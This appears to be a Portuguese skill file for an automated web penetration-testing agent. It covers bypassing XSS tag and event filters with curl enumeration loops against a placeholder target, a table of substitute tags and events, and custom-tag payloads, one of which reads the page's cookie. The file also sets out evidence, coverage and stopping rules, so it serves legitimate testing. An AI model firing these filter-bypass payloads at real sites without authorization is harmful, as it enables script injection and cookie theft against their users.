---
title: XSS — Bypass de filtros de tag (substituição e custom tags)
tags: [xss, bypass, filtro, waf, tag, custom-tag, evento, svg, mathml]
upstream: xss-skills-material/Evasão de XSS com Substituição de Tags HTML.md, xss-skills-material/XSS via custom tags.md
---

# XSS — bypass de filtros de tag

> Quando `<script>`, `<img>`, `onerror` estão bloqueados, o problema não é
> "não tem XSS": é encontrar uma tag ou evento que o filtro esqueceu.

## Quando usar

- O payload de execução foi filtrado/removido (não apenas codificado).
- A aplicação aceita HTML mas remove um conjunto de tags/eventos conhecidos.
- Você precisa enumerar sistematicamente o que passa.

## 1. Enumerar tags permitidas (em massa)

Em vez de adivinhar, envie um lote de tags com o canário e veja quais
sobrevivem no HTML:

```bash
CANARY=xss93471
for T in script img svg math details marquee keygen object iframe body video audio source; do
  printf '%s: ' "$T"
  curl -sk "https://ALVO/?q=<${T}>${CANARY}</${T}>" | grep -c ">${CANARY}</${T}" || true
done
```

Também confirme que a tag foi aceita pelo padrão de fechamento:

```
grep -o ">xss93471</[a-z0-9]*" resp.html
```

Depois repita para **eventos**:

```bash
for E in onerror onload onfocus onfocusin onblur ontoggle onstart onpointerenter onauxclick onanimationstart ontransitionstart onpageshow; do
  printf '%s: ' "$E"
  curl -sk "https://ALVO/?q=<xss ${E}=alert(93471)>" | grep -c "${E}=alert(93471)" || true
done
```

## 2. Tabela de substituição

| Bloqueado | Substituto |
|---|---|
| `<script>` | `<math><mtext><script>alert(93471)</script></mtext></math>` |
| `<script>` | `<svg><script>alert(93471)</script></svg>` |
| `onerror` | `ontoggle`, `onfocus`, `onfocusin`, `onpointerenter`, `onauxclick`, `onanimationstart` |
| `<img onerror>` | `<details open ontoggle=...>`, `<marquee onstart=...>`, `<keygen autofocus onfocus=...>` |
| `alert` | `prompt`, `confirm`, `window['alert']`, `(1,alert)` |
| `(` `)` | `alert\`93471\`` |

Tags e eventos menos filtrados que costumam funcionar:

```html
<details open ontoggle=alert(93471)>
<marquee onstart=alert(93471)>
<keygen autofocus onfocus=alert(93471)>
<math><mtext><script>alert(93471)</script></mtext></math>
<object data="javascript:alert(93471)"></object>
<body onpageshow=alert(93471)>
```

## 3. Custom tags (quando todas as tags conhecidas são bloqueadas)

O parser HTML5 **não rejeita** tags desconhecidas: qualquer `<nome ...>` vira um
elemento no DOM, herda eventos e aceita `id`, `tabindex`, `autofocus`,
`contenteditable`.

Payload base:

```html
<xss id=x onfocus=alert(93471) tabindex=1>#x
```

Por que cada parte importa:

| Parte | Função |
|---|---|
| `<xss` | nome arbitrário (`<abc123`, `<payload`, `<a1b2c3` também servem) |
| `id=x` | permite foco via hash |
| `onfocus=...` | executa ao receber foco |
| `tabindex=1` | torna o elemento focável |
| `#x` | foca o elemento com `id=x` ao carregar |

Sem interação (mais confiável em relatório):

```html
<xss autofocus onfocus=alert(93471) tabindex=1>
<xss style="animation: x 0.001s" onanimationstart=alert(93471)>
```

Com interação (quando `autofocus` é filtrado):

```html
<xss style="display:block;width:100%;height:100px" onclick=alert(93471)>clique</xss>
<xss style="display:block;position:fixed;top:0;left:0;width:100%;height:100%" onmouseover=alert(93471)>
```

Bypass de filtros que conhecem o nome da tag/evento:

```html
<abc123 autofocus onfocus=alert(93471) tabindex=1>     <!-- nome diferente -->
<xss autofocus onfocusin=alert(93471) tabindex=1>      <!-- evento diferente -->
<xss autofocus onfocus=prompt(93471) tabindex=1>       <!-- função diferente -->
<xss autofocus onfocus=alert\`93471\` tabindex=1>       <!-- sem parênteses -->
<xss autofocus onfocus=alert(window.document.cookie)>  <!-- sem "document" direto -->
```

## 4. Quando `<` é removido por completo

Sem `<`, não há injeção de tag. Verifique:

- contexto de atributo: talvez você só precise de aspas (`xss-atributos-e-urls`);
- string JS: `xss-bypass-encoding-js`;
- URL: `javascript:`/`data:` sem tag.

Não insista em custom tags se o `<` não chega ao HTML.

## Evidência mínima (`record_finding`)

- `evidence`: HTML renderizado com a tag customizada/evento alternativo e o
  canário, mostrando que o filtro não removeu.
- `control_evidence`: o mesmo payload com `<script>` (mostrando que **aquele**
  foi removido) — isso prova que houve bypass de filtro, não que o site não
  filtra nada.
- `impact`: se o payload exige clique/foco, declare a interação.

## Cobertura (`record_coverage`)

- `enumeracao-tags` — quais tags passam?
- `enumeracao-eventos` — quais eventos passam?
- `custom-tag` — tag arbitrária funciona?
- `sem-interacao` — `autofocus`/`onanimationstart` funcionam?

## Falsos positivos e kill signals

- Tag customizada aparece no HTML mas o navegador a remove/neutraliza por CSP ou
  por sanitização no cliente (DOM) — sem navegador, trate como hipótese.
- `onanimationstart`/`ontransitionstart` só disparam se o CSS for aplicado;
  em elemento `display:none` não dispara.
- Filtro remove apenas `<script>` mas mantém `<img onerror>`: isso não é bypass,
  é filtro fraco — registre como XSS normal.
- Payload refletido em atributo `style` com CSS sanitizado.

## Orçamento e parada

- Enumerar tags/eventos é barato (1 requisição por lote); faça isso antes de
  testar payloads complexos.
- Se `<` passa e nenhuma tag/evento funciona, o bloqueio é por allowlist
  restritiva: pare e registre a limitação.
